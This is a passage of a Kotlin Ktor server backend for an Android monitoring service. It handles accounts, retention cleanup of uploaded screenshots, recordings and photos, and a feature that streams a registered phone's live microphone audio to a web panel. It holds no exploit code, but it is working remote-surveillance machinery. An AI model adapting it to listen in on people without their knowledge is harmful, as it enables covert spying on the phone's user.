            .also { if (token != null) it.continuationToken(token) }.build()
        val resp = s3.listObjectsV2(req)
        resp.commonPrefixes().forEach { cp ->
            val id = cp.prefix().removePrefix("uploads/").trimEnd('/')
            if (id.isNotBlank() && id != "landing") r2DeviceIds.add(id)
        }
        token = if (resp.isTruncated == true) resp.nextContinuationToken() else null
    } while (token != null)

    val orphans = r2DeviceIds - activeIds
    println("R2 ORPHAN CLEANUP: ${orphans.size} órfãos de ${r2DeviceIds.size} prefixos encontrados")
    for (devId in orphans) {
        try {
            deleteDeviceR2Files(s3, devId)
            println("R2 ORPHAN CLEANUP: Excluídos arquivos do dispositivo órfão $devId")
        } catch (e: Exception) {
            println("R2 ORPHAN CLEANUP: Falha ao limpar $devId: ${e.message}")
        }
    }
    println("R2 ORPHAN CLEANUP: Concluído. ${orphans.size} dispositivos órfãos removidos.")
}

fun startDeviceCleanupJob() {
    val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    scope.launch {
        var lastOrphanCleanup = 0L
        while (true) {
            kotlinx.coroutines.delay(3_600_000L) // run every hour
            val nowMs = System.currentTimeMillis()
            val trialLimit      = nowMs - 7L  * 24 * 60 * 60 * 1000  // 7 days
            val waitLimit       = nowMs - 48L * 60 * 60 * 1000        // 48 hours
            val retentionCutoff = nowMs - 90L * 24 * 60 * 60 * 1000  // 90 days

            val deletedDeviceIds = mutableListOf<String>()

            transaction {
                // Delete expired trial devices (7 days exceeded, still inactive)
                val expiredTrialIds = DevicesTable
                    .select { DevicesTable.isActive eq false }
                    .mapNotNull { row ->
                        val ts = row[DevicesTable.trialStartedAt]
                        if (ts != null && ts < trialLimit) row[DevicesTable.id] else null
                    }
                deletedDeviceIds.addAll(expiredTrialIds)
                for (devId in expiredTrialIds) DevicesTable.deleteWhere { DevicesTable.id eq devId }

                // Delete expired waiting devices (48h exceeded, still inactive)
                val expiredWaitIds = DevicesTable
                    .select { DevicesTable.isActive eq false }
                    .mapNotNull { row ->
                        val ws = row[DevicesTable.waitStartedAt]
                        if (ws != null && ws < waitLimit) row[DevicesTable.id] else null
                    }
                deletedDeviceIds.addAll(expiredWaitIds)
                for (devId in expiredWaitIds) DevicesTable.deleteWhere { DevicesTable.id eq devId }

                // Purge high-volume tables older than 90 days to prevent unbounded growth
                TelemetryTable.deleteWhere { TelemetryTable.timestamp less retentionCutoff }
                LogsTable.deleteWhere { LogsTable.timestamp less retentionCutoff }
            }

            val s3 = s3Client
            if (s3 != null) {
                // 1. Apaga R2 dos dispositivos expirados deletados agora
                for (devId in deletedDeviceIds) {
                    try {
                        deleteDeviceR2Files(s3, devId)
                        println("R2 CLEANUP: Removidos arquivos do dispositivo expirado $devId")
                    } catch (e: Exception) {
                        println("R2 CLEANUP: Falha ao limpar $devId: ${e.message}")
                    }
                }

                // 2. Limpeza por tempo (screenshots 7d, gravações/áudio 30d, fotos 60d)
                val activeDeviceIds = transaction { DevicesTable.selectAll().map { it[DevicesTable.id] } }
                for (devId in activeDeviceIds) {
                    for ((mediaType, maxAgeMs) in R2_RETENTION_MS) {
                        try {
                            val n = deleteOldR2Objects(s3, "uploads/$devId/$mediaType/", nowMs - maxAgeMs)
                            if (n > 0) println("R2 CLEANUP: $n objetos antigos removidos de uploads/$devId/$mediaType/")
                        } catch (e: Exception) {
                            println("R2 CLEANUP: Falha time-based $devId/$mediaType: ${e.message}")
                        }
                    }
                }

                // 3. Limpeza de órfãos (uma vez por dia)
                if (nowMs - lastOrphanCleanup > 24L * 3600 * 1000) {
                    lastOrphanCleanup = nowMs
                    scope.launch {
                        try { runR2OrphanCleanup(s3) }
                        catch (e: Exception) { println("R2 ORPHAN CLEANUP: Erro: ${e.message}") }
                    }
                }
            } else {
                // Fallback: limpa disco local para dispositivos deletados
                for (devId in deletedDeviceIds) {
                    java.io.File("uploads/$devId").deleteRecursively()
                }
            }
        }
    }
}

fun main() {
    // Initialize Database
    initDatabase()
    startDeviceCleanupJob()

    embeddedServer(Netty, port = 8080, host = "0.0.0.0", configure = {
        responseWriteTimeoutSeconds = 300  // 5 min — allows large R2 uploads (APK, video) to complete
    }) {
        install(WebSockets) {
            pingPeriod = Duration.ofSeconds(20)   // server pings client every 20s
            timeout    = Duration.ofSeconds(300)  // allow up to 5min without pong (Doze mode on Chinese OEMs)
            maxFrameSize = Long.MAX_VALUE
            masking = false
        }
        install(ContentNegotiation) {
            json(Json {
                prettyPrint = true
                isLenient = true
                ignoreUnknownKeys = true
            })
        }

        // Single app/container answering on three domains (Coolify routes all of them here):
        //   androidprotect.appbr.pro → device dashboard (index.html, unchanged)
        //   grampol.appbr.pro        → public marketing landing page
        //   admpainel.appbr.pro      → landing-page admin CMS (session-gated, see assertLandingAdmin)
        // Intercepted before routing so it can short-circuit "/" without clashing with staticFiles.
        intercept(ApplicationCallPipeline.Plugins) {
            if (call.request.path() == "/") {
                val host = call.request.host()
                val staticDir = File("server/src/main/resources/static")
                val file = when {
                    host.startsWith("grampol.") -> File(staticDir, "landing.html")
                    host.startsWith("admpainel.") -> File(staticDir, "admin-landing.html")
                    host.startsWith("superadmin.") -> File(staticDir, "superadmin.html")
                    else -> null
                }
                if (file != null && file.exists()) {
                    call.respondBytes(file.readBytes(), io.ktor.http.ContentType.Text.Html)
                    finish()
                }
            }
        }

        routing {
            // ── Terms of Use: Accept ─────────────────────────────────────────
            post("/api/terms-accept") {
                try {
                    val body       = call.receive<Map<String, String>>()
                    val deviceId   = body["deviceId"]   ?: ""
                    val userId     = body["userId"]
                    val appVersion = body["appVersion"] ?: ""
                    val ip         = call.request.headers["X-Forwarded-For"]?.split(",")?.firstOrNull()?.trim()
                                  ?: call.request.local.remoteHost

                    transaction {
                        TermsAcceptanceTable.insert {
                            it[TermsAcceptanceTable.deviceId]   = deviceId
                            it[TermsAcceptanceTable.userId]     = userId
                            it[TermsAcceptanceTable.ip]         = ip
                            it[TermsAcceptanceTable.appVersion] = appVersion
                            it[TermsAcceptanceTable.platform]   = "android"
                            it[TermsAcceptanceTable.acceptedAt] = System.currentTimeMillis()
                        }
                    }
                    call.respond(mapOf("ok" to true))
                } catch (e: Exception) {
                    call.respond(HttpStatusCode.InternalServerError, mapOf("error" to (e.message ?: "Erro interno")))
                }
            }

            // ── Auth: Register ────────────────────────────────────────────────
            post("/api/auth/register") {
                try {
                    val body = call.receive<Map<String, String>>()
                    val email    = body["email"]?.trim()?.lowercase() ?: return@post call.respond(mapOf("error" to "Email obrigatório"))
                    val username = body["username"]?.trim() ?: return@post call.respond(mapOf("error" to "Nome obrigatório"))
                    val password = body["password"] ?: return@post call.respond(mapOf("error" to "Senha obrigatória"))

                    if (password.length < 6) return@post call.respond(mapOf("error" to "Senha deve ter pelo menos 6 caracteres"))

                    val exists = transaction { UsersTable.select { UsersTable.email eq email }.count() > 0 }
                    if (exists) return@post call.respond(mapOf("error" to "Este e-mail já está cadastrado"))

                    val linkToken = generateLinkToken()
                    val userId = transaction {
                        UsersTable.insert {
                            it[UsersTable.email]     = email
                            it[UsersTable.username]  = username
                            it[UsersTable.passHash]  = hashPassword(password)
                            it[UsersTable.linkToken] = linkToken
                            it[UsersTable.createdAt] = System.currentTimeMillis()
                        } get UsersTable.id
                    }

                    val sessionToken = generateSessionToken()
                    transaction {
                        SessionsTable.insert {
                            it[SessionsTable.token]     = sessionToken
                            it[SessionsTable.userId]    = userId
                            it[SessionsTable.expiresAt] = System.currentTimeMillis() + 30L * 24 * 60 * 60 * 1000 // 30 dias
                        }
                    }

                    // Start 7-day free trial for new users
                    createTrialSubscription(userId)

                    call.respond(AuthResponse(
                        token = sessionToken,
                        user  = UserInfo(userId, username, email, linkToken)
                    ))
                } catch (e: Exception) {
                    call.respond(io.ktor.http.HttpStatusCode.InternalServerError, mapOf("error" to (e.message ?: "Erro interno")))
                }
            }

            // ── Auth: Login ───────────────────────────────────────────────────
            post("/api/auth/login") {
                try {
                    val body     = call.receive<Map<String, String>>()
                    val email    = body["email"]?.trim()?.lowercase() ?: return@post call.respond(mapOf("error" to "Email obrigatório"))
                    val password = body["password"] ?: return@post call.respond(mapOf("error" to "Senha obrigatória"))

                    val userRow = transaction {
                        UsersTable.select { UsersTable.email eq email }.firstOrNull()
                    } ?: return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "E-mail ou senha inválidos"))

                    if (!verifyPassword(password, userRow[UsersTable.passHash])) {
                        return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "E-mail ou senha inválidos"))
                    }

                    // Opportunistically upgrade legacy SHA-256 hashes to PBKDF2 now that we have the plaintext
                    if (isLegacyPasswordHash(userRow[UsersTable.passHash])) {
                        val newHash = hashPassword(password)
                        transaction {
                            UsersTable.update({ UsersTable.id eq userRow[UsersTable.id] }) {
                                it[passHash] = newHash
                            }
                        }
                    }

                    val sessionToken = generateSessionToken()
                    transaction {
                        SessionsTable.insert {
                            it[SessionsTable.token]     = sessionToken
                            it[SessionsTable.userId]    = userRow[UsersTable.id]
                            it[SessionsTable.expiresAt] = System.currentTimeMillis() + 30L * 24 * 60 * 60 * 1000
                        }
                    }

                    call.respond(AuthResponse(
                        token = sessionToken,
                        user  = UserInfo(
                            id        = userRow[UsersTable.id],
                            username  = userRow[UsersTable.username],
                            email     = userRow[UsersTable.email],
                            linkToken = userRow[UsersTable.linkToken]
                        )
                    ))
                } catch (e: Exception) {
                    call.respond(io.ktor.http.HttpStatusCode.InternalServerError, mapOf("error" to (e.message ?: "Erro interno")))
                }
            }

            // ── Auth: Validar link token (usado pelo app no fluxo "Código Direto") ──
            post("/api/auth/verify-link-token") {
                val body  = runCatching { call.receive<Map<String, String>>() }.getOrNull()
                val token = body?.get("linkToken")?.trim()?.uppercase()
                if (token.isNullOrBlank()) {
                    return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "linkToken obrigatório"))
                }
                val row = transaction {
                    UsersTable.select { UsersTable.linkToken eq token }.firstOrNull()
                }
                if (row == null) {
                    return@post call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Código inválido ou expirado"))
                }
                // Cria uma sessão temporária para que o app possa autenticar normalmente
                val sessionToken = generateSessionToken()
                val expiresAt    = System.currentTimeMillis() + 30L * 24 * 60 * 60 * 1000
                transaction {
                    SessionsTable.insert {
                        it[SessionsTable.token]     = sessionToken
                        it[SessionsTable.userId]    = row[UsersTable.id]
                        it[SessionsTable.expiresAt] = expiresAt
                    }
                }
                call.respond(AuthResponse(
                    token = sessionToken,
                    user  = UserInfo(
                        id        = row[UsersTable.id],
                        username  = row[UsersTable.username],
                        email     = row[UsersTable.email],
                        linkToken = row[UsersTable.linkToken]
                    )
                ))
            }

            // ── Auth: Me ──────────────────────────────────────────────────────
            get("/api/auth/me") {
                val userId = getSessionUserId(call) ?: return@get call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val row = transaction { UsersTable.select { UsersTable.id eq userId }.firstOrNull() }
                    ?: return@get call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Usuário não encontrado"))
                call.respond(UserInfo(
                    id        = row[UsersTable.id],
                    username  = row[UsersTable.username],
                    email     = row[UsersTable.email],
                    linkToken = row[UsersTable.linkToken]
                ))
            }

            // ── Auth: Logout ──────────────────────────────────────────────────
            post("/api/auth/logout") {
                val header = call.request.headers["Authorization"] ?: return@post call.respond(mapOf("ok" to true))
                val token  = header.removePrefix("Bearer ").trim()
                transaction { SessionsTable.deleteWhere { SessionsTable.token eq token } }
                call.respond(mapOf("ok" to true))
            }

            // ── Gravador: Registrar/renomear aparelho ─────────────────────────
            post("/api/gravador/register-device") {
                val userId = getSessionUserId(call)
                    ?: return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val body = runCatching { call.receive<Map<String, String>>() }.getOrNull()
                val nickname = body?.get("nickname")?.trim()?.take(100)
                if (nickname.isNullOrBlank()) {
                    return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Apelido obrigatório"))
                }
                val existingToken = body["deviceToken"]?.trim()
                val deviceToken = if (!existingToken.isNullOrBlank()) {
                    // Try to rename existing device; if stale/not found, create a new one
                    val updated = transaction {
                        GravadorDevicesTable.update({
                            (GravadorDevicesTable.deviceToken eq existingToken) and
                            (GravadorDevicesTable.ownerId eq userId)
                        }) { it[GravadorDevicesTable.nickname] = nickname }
                    }
                    if (updated > 0) {
                        existingToken
                    } else {
                        val newToken = UUID.randomUUID().toString().replace("-", "")
                        transaction {
                            GravadorDevicesTable.insert {
                                it[GravadorDevicesTable.deviceToken] = newToken
                                it[GravadorDevicesTable.ownerId]     = userId
                                it[GravadorDevicesTable.nickname]    = nickname
                                it[GravadorDevicesTable.createdAt]   = System.currentTimeMillis()
                            }
                        }
                        newToken
                    }
                } else {
                    // Create new device
                    val newToken = UUID.randomUUID().toString().replace("-", "")
                    transaction {
                        GravadorDevicesTable.insert {
                            it[GravadorDevicesTable.deviceToken] = newToken
                            it[GravadorDevicesTable.ownerId]     = userId
                            it[GravadorDevicesTable.nickname]    = nickname
                            it[GravadorDevicesTable.createdAt]   = System.currentTimeMillis()
                        }
                    }
                    newToken
                }
                call.respond(mapOf("deviceToken" to deviceToken, "nickname" to nickname))
            }

            // ── Gravador: Verificar se token de aparelho é válido ────────────
            get("/api/gravador/verify-device") {
                val userId = getSessionUserId(call)
                    ?: return@get call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceToken = call.request.queryParameters["deviceToken"]?.trim()
                if (deviceToken.isNullOrBlank()) {
                    return@get call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                }
                val exists = transaction {
                    GravadorDevicesTable
                        .select { (GravadorDevicesTable.deviceToken eq deviceToken) and (GravadorDevicesTable.ownerId eq userId) }
                        .count() > 0
                }
                if (exists) call.respond(mapOf("valid" to true))
                else call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Aparelho não encontrado"))
            }

            // ── Gravador: Listar aparelhos do usuário ─────────────────────────
            get("/api/gravador/my-devices") {
                val userId = getSessionUserId(call)
                    ?: return@get call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val rows = transaction {
                    GravadorDevicesTable
                        .select { GravadorDevicesTable.ownerId eq userId }
                        .orderBy(GravadorDevicesTable.createdAt, org.jetbrains.exposed.sql.SortOrder.DESC)
                        .toList()
                }
                val r2 = s3Client
                data class AudioEntry(val name: String, val url: String, val size: Long, val createdAt: Long)
                val jsonArray = buildJsonArray {
                    for (row in rows) {
                        val dt = row[GravadorDevicesTable.deviceToken]
                        val audioEntries: List<AudioEntry> = if (r2 != null) {
                            // R2 armazenamento: listar do bucket (arquivos locais são deletados após upload)
                            try {
                                val prefix = "uploads/$dt/audio/"
                                val listReq = ListObjectsV2Request.builder()
                                    .bucket(r2BucketName)
                                    .prefix(prefix)
                                    .build()
                                r2.listObjectsV2(listReq).contents()
                                    .filter { it.key().substringAfterLast("/").isNotBlank() }
                                    .sortedByDescending { it.lastModified().toEpochMilli() }
                                    .map { obj ->
                                        AudioEntry(
                                            name = obj.key().substringAfterLast("/"),
                                            url  = "$r2PublicUrl/${obj.key()}",
                                            size = obj.size(),
                                            createdAt = obj.lastModified().toEpochMilli()
                                        )
                                    }
                            } catch (e: Exception) {
                                println("my-devices R2 list error for $dt: ${e.message}")
                                emptyList()
                            }
                        } else {
                            // Armazenamento local
                            val audioDir = File("uploads/$dt/audio")
                            audioDir.listFiles()?.filter { it.isFile }?.sortedByDescending { it.lastModified() }?.map { f ->
                                AudioEntry(f.name, "/uploads/$dt/audio/${f.name}", f.length(), f.lastModified())
                            } ?: emptyList()
                        }
                        addJsonObject {
                            put("deviceToken", dt)
                            put("nickname", row[GravadorDevicesTable.nickname])
                            put("createdAt", row[GravadorDevicesTable.createdAt])
                            put("lastAudioAt", row[GravadorDevicesTable.lastAudioAt] ?: 0L)
                            put("audioCount", audioEntries.size)
                            put("audios", buildJsonArray {
                                for (a in audioEntries) {
                                    addJsonObject {
                                        put("name", a.name)
                                        put("url", a.url)
                                        put("size", a.size)
                                        put("createdAt", a.createdAt)
                                    }
                                }
                            })
                        }
                    }
                }
                call.respondText(Json.encodeToString(jsonArray), io.ktor.http.ContentType.Application.Json)
            }

            // ── Gravador: Excluir aparelho ────────────────────────────────────
            delete("/api/gravador/devices/{deviceToken}") {
                val userId = getSessionUserId(call)
                    ?: return@delete call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceToken = call.parameters["deviceToken"]?.trim()
                if (deviceToken.isNullOrBlank()) {
                    return@delete call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                }
                val deleted = transaction {
                    GravadorDevicesTable.deleteWhere {
                        (GravadorDevicesTable.deviceToken eq deviceToken) and (GravadorDevicesTable.ownerId eq userId)
                    }
                }
                if (deleted == 0) {
                    call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Aparelho não encontrado"))
                } else {
                    File("uploads/$deviceToken").deleteRecursively()
                    call.respond(mapOf("success" to true))
                }
            }

            // ── Gravador: Áudio ao vivo ───────────────────────────────────────
            // Panel starts a live listen session
            post("/api/gravador/live/start/{deviceToken}") {
                val userId = getSessionUserId(call)
                    ?: return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceToken = call.parameters["deviceToken"]?.trim()
                    ?: return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                val owns = transaction {
                    GravadorDevicesTable.select {
                        (GravadorDevicesTable.deviceToken eq deviceToken) and (GravadorDevicesTable.ownerId eq userId)
                    }.count() > 0
                }
                if (!owns) return@post call.respond(io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))
                liveListenExpiry[deviceToken] = System.currentTimeMillis() + 120_000L
                liveChunkQueues.getOrPut(deviceToken) { LinkedBlockingQueue(200) }
                call.respond(mapOf("ok" to true))
            }

            // Panel refreshes/stops the listen session
            delete("/api/gravador/live/start/{deviceToken}") {
                val userId = getSessionUserId(call)
                    ?: return@delete call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceToken = call.parameters["deviceToken"]?.trim()
                    ?: return@delete call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                liveListenExpiry.remove(deviceToken)
                liveChunkQueues.remove(deviceToken)
                call.respond(mapOf("ok" to true))
            }

            // App polls for command (linkToken auth — same as upload)
            get("/api/gravador/live/command/{deviceToken}") {
                val deviceToken = call.parameters["deviceToken"]?.trim()
                    ?: return@get call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                if (!assertUploadAllowed(call, deviceToken)) return@get
                val expiry = liveListenExpiry[deviceToken] ?: 0L
                val active = expiry > System.currentTimeMillis()
                call.respond(mapOf("stream" to active))
            }

            // App sends a PCM chunk (linkToken auth)
            post("/api/gravador/live/chunk/{deviceToken}") {
                val deviceToken = call.parameters["deviceToken"]?.trim()
                    ?: return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                if (!assertUploadAllowed(call, deviceToken)) return@post
                val bytes = call.receive<ByteArray>()
                val sr = call.request.headers["X-SR"]?.toIntOrNull()?.takeIf { it > 0 } ?: 44100
                liveChunkQueues[deviceToken]?.offer(Pair(sr, bytes))
                liveListenExpiry[deviceToken]?.let { exp ->
                    if (exp > 0L && exp - System.currentTimeMillis() < 60_000L) {
                        liveListenExpiry[deviceToken] = System.currentTimeMillis() + 120_000L
                    }
                }
                call.respond(mapOf("ok" to true))
            }

            // Panel subscribes via SSE to receive PCM chunks as base64
            // EventSource cannot send custom headers, so accept token via query param as fallback
            get("/api/gravador/live/stream/{deviceToken}") {
                val userId = getSessionUserId(call) ?: run {
                    val qt = call.request.queryParameters["token"]?.trim()
                    if (!qt.isNullOrBlank()) {
                        transaction {
                            SessionsTable.select { SessionsTable.token eq qt }
                                .firstOrNull()
                                ?.let { if (it[SessionsTable.expiresAt] > System.currentTimeMillis()) it[SessionsTable.userId] else null }
                        }
                    } else null
                } ?: return@get call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceToken = call.parameters["deviceToken"]?.trim()
                    ?: return@get call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "deviceToken obrigatório"))
                val owns = transaction {
                    GravadorDevicesTable.select {
                        (GravadorDevicesTable.deviceToken eq deviceToken) and (GravadorDevicesTable.ownerId eq userId)
                    }.count() > 0
                }
                if (!owns) return@get call.respond(io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))
                val queue = liveChunkQueues.getOrPut(deviceToken) { LinkedBlockingQueue<Pair<Int, ByteArray>>(200) }
                call.response.header("Cache-Control", "no-cache")
                call.response.header("X-Accel-Buffering", "no")
                call.respondTextWriter(contentType = io.ktor.http.ContentType.Text.EventStream) {
                    write("retry: 1000\n\n")
                    flush()
                    try {
                        while (true) {
                            val expiry = liveListenExpiry[deviceToken] ?: break
                            if (System.currentTimeMillis() > expiry + 2_000L) break
                            val chunk = queue.poll(3, java.util.concurrent.TimeUnit.SECONDS)
                            if (chunk != null) {
                                val (sr, pcm) = chunk
                                val b64 = Base64.getEncoder().encodeToString(pcm)
                                write("data: $sr|$b64\n\n")
                                flush()
                            } else {
                                write(": heartbeat\n\n")
                                flush()
                            }
                        }
                        write("event: closed\ndata: done\n\n")
                        flush()
                    } finally {
                        // Only clean up the queue — liveListenExpiry is owned by the start/stop
                        // endpoints so SSE auto-reconnect can resume without user clicking again.
                        liveChunkQueues.remove(deviceToken)
                    }
                }
            }

            // ── Auth: Change Password ─────────────────────────────────────────
            post("/api/auth/change-password") {
                val userId = getSessionUserId(call)
                    ?: return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                try {
                    val body = call.receive<Map<String, String>>()
                    val currentPassword = body["currentPassword"]
                        ?: return@post call.respond(mapOf("error" to "Senha atual obrigatória"))
                    val newPassword = body["newPassword"]
                        ?: return@post call.respond(mapOf("error" to "Nova senha obrigatória"))

                    if (newPassword.length < 6)
                        return@post call.respond(mapOf("error" to "Nova senha deve ter pelo menos 6 caracteres"))

                    val userRow = transaction { UsersTable.select { UsersTable.id eq userId }.firstOrNull() }
                        ?: return@post call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Usuário não encontrado"))

                    if (!verifyPassword(currentPassword, userRow[UsersTable.passHash]))
                        return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Senha atual incorreta"))

                    val newHash = hashPassword(newPassword)
                    transaction {
                        UsersTable.update({ UsersTable.id eq userId }) { it[passHash] = newHash }
                    }
                    call.respond(mapOf("success" to true, "message" to "Senha alterada com sucesso"))
                } catch (e: Exception) {
                    call.respond(io.ktor.http.HttpStatusCode.InternalServerError, mapOf("error" to (e.message ?: "Erro interno")))
                }
            }

            // ── Auth: Change Email ────────────────────────────────────────────
            post("/api/auth/change-email") {
                val userId = getSessionUserId(call)
                    ?: return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                try {
                    val body = call.receive<Map<String, String>>()
                    val currentPassword = body["currentPassword"]
                        ?: return@post call.respond(mapOf("error" to "Senha atual obrigatória"))
                    val newEmail = body["newEmail"]?.trim()?.lowercase()
                        ?: return@post call.respond(mapOf("error" to "Novo e-mail obrigatório"))

                    if (newEmail.isBlank() || !newEmail.contains("@"))
                        return@post call.respond(mapOf("error" to "E-mail inválido"))

                    val userRow = transaction { UsersTable.select { UsersTable.id eq userId }.firstOrNull() }
                        ?: return@post call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Usuário não encontrado"))

                    if (!verifyPassword(currentPassword, userRow[UsersTable.passHash]))
                        return@post call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Senha atual incorreta"))

                    // Check duplicate (another user already owns this e-mail)
                    val taken = transaction {
                        UsersTable.select { (UsersTable.email eq newEmail) and (UsersTable.id neq userId) }.count() > 0
                    }
                    if (taken) return@post call.respond(mapOf("error" to "Este e-mail já está em uso por outra conta"))

                    transaction {
                        UsersTable.update({ UsersTable.id eq userId }) { it[email] = newEmail }
                    }
                    call.respond(mapOf("success" to true, "email" to newEmail, "message" to "E-mail alterado com sucesso"))
                } catch (e: Exception) {
                    call.respond(io.ktor.http.HttpStatusCode.InternalServerError, mapOf("error" to (e.message ?: "Erro interno")))
                }
            }

            // Serve frontend config (API keys from env vars — never hardcoded in source)
            get("/api/config") {
                // Reads from env var; falls back to built-in key if not configured
                val mapsKey = System.getenv("GOOGLE_MAPS_API_KEY") ?: ""
                val mapboxToken = System.getenv("MAPBOX_TOKEN") ?: ""
                call.respond(mapOf("mapsKey" to mapsKey, "mapboxToken" to mapboxToken))
            }

            // ── Landing Page CMS ──────────────────────────────────────────────

            // Public: current landing page content (hero, carousel, videos, features, pricing, apk, footer)
            get("/api/landing/content") {
                val json = transaction {
                    LandingContentTable.select { LandingContentTable.id eq 1 }.firstOrNull()?.get(LandingContentTable.contentJson)
                } ?: DEFAULT_LANDING_CONTENT
                call.respondText(json, io.ktor.http.ContentType.Application.Json)
            }

            // Admin-only: replace the entire landing page content JSON
            post("/api/landing/content") {
                if (assertLandingAdmin(call) == null) return@post
                val body = try { call.receiveText() } catch (e: Exception) {
                    return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Corpo inválido"))
                }
                // Validate it's well-formed JSON before persisting
                try { Json.parseToJsonElement(body) } catch (e: Exception) {
                    return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "JSON inválido: ${e.message}"))
                }
                transaction {
                    val updated = LandingContentTable.update({ LandingContentTable.id eq 1 }) {
                        it[contentJson] = body
                        it[updatedAt] = System.currentTimeMillis()
                    }
                    if (updated == 0) {
                        LandingContentTable.insert {
                            it[id] = 1
                            it[contentJson] = body
                            it[updatedAt] = System.currentTimeMillis()
                        }
                    }
                }
                call.respond(mapOf("success" to true))
            }

            // Admin-only: upload a carousel image, demo/install video, or the APK file.
            // Mirrors the /upload/photo pattern (R2 with local disk fallback).
            post("/api/landing/upload-asset") {
                try {
                    if (assertLandingAdmin(call) == null) return@post
                    val kind = call.request.queryParameters["kind"] ?: "image" // image | video | apk
                    val subDir = when (kind) {
                        "video" -> "videos"
                        "apk" -> "apk"
                        else -> "images"
                    }
                    println("UPLOAD/landing-asset: START kind=$kind contentLength=${call.request.headers["Content-Length"]}")
                    val multipart = call.receiveMultipart()
                    val assetsDir = File("uploads/landing/$subDir").apply { mkdirs() }
                    var savedFile: File? = null
                    var originalName = "asset"
                    var bytesWritten = 0L

                    try {
                        multipart.forEachPart { part ->
                            if (part is PartData.FileItem) {
                                originalName = part.originalFileName ?: "asset"
                                val ext = originalName.substringAfterLast('.', "bin").lowercase()
                                val safeExt = if (isSafeFilename("x.$ext")) ext else "bin"
                                val fileName = "${kind}_${System.currentTimeMillis()}.$safeExt"
                                val file = File(assetsDir, fileName)
                                part.streamProvider().use { input ->
                                    file.outputStream().use { output -> bytesWritten = input.copyTo(output) }
                                }
                                savedFile = file
                                println("UPLOAD/landing-asset: wrote ${bytesWritten} bytes to ${file.absolutePath}")
                            }
                            part.dispose()
                        }
                    } catch (e: Exception) {
                        e.printStackTrace()
                        println("UPLOAD/landing-asset: multipart error: ${e.javaClass.name}: ${e.message}")
                        return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest,
                            mapOf("success" to false, "error" to "Multipart error: ${e.message}"))
                    }

                    val file = savedFile ?: return@post call.respond(io.ktor.http.HttpStatusCode.BadRequest,
                        mapOf("success" to false, "error" to "No file received"))

                    // Serve from local disk immediately — R2 upload runs in background to avoid
                    // Cloudflare's 100s proxy timeout on large files (APK ~22MB). Files are
                    // available via GET /uploads/landing/<subDir>/<name>.
                    val fileUrl = "/uploads/landing/$subDir/${file.name}"
                    println("UPLOAD/landing-asset: DONE fileUrl=$fileUrl bytes=$bytesWritten")
                    call.respond(mapOf("success" to true, "url" to fileUrl, "originalName" to originalName))

                    // Background R2 mirror (best-effort — not part of the response path)
                    val client = s3Client
                    if (client != null) {
                        backgroundScope.launch {
                            try {
                                val r2Key = "uploads/landing/$subDir/${file.name}"
                                val contentType = getContentType(file.extension)
                                val putReq = PutObjectRequest.builder()
                                    .bucket(r2BucketName)
                                    .key(r2Key)
                                    .contentType(contentType)
                                    .build()
                                client.putObject(putReq, RequestBody.fromFile(file))
                                println("R2 STORAGE (bg): Landing asset mirrored to R2: $r2Key")
                            } catch (e: Exception) {
                                println("R2 STORAGE (bg): mirror failed for ${file.name}: ${e.javaClass.name}: ${e.message}")
                            }
                        }
                    }
                } catch (e: Throwable) {
                    e.printStackTrace()
                    println("UPLOAD/landing-asset: FATAL ${e.javaClass.name}: ${e.message}")
                    call.respond(io.ktor.http.HttpStatusCode.InternalServerError,
                        mapOf("success" to false, "error" to "${e.javaClass.simpleName}: ${e.message}"))
                }
            }

            // Serve landing assets (APK, images, videos) directly from local disk.
            // Local disk is the source of truth for these — R2 mirror runs in background.
            get("/uploads/landing/{subDir}/{name}") {
                val subDir = call.parameters["subDir"] ?: return@get call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Missing subDir"))
                val name = call.parameters["name"] ?: return@get call.respond(
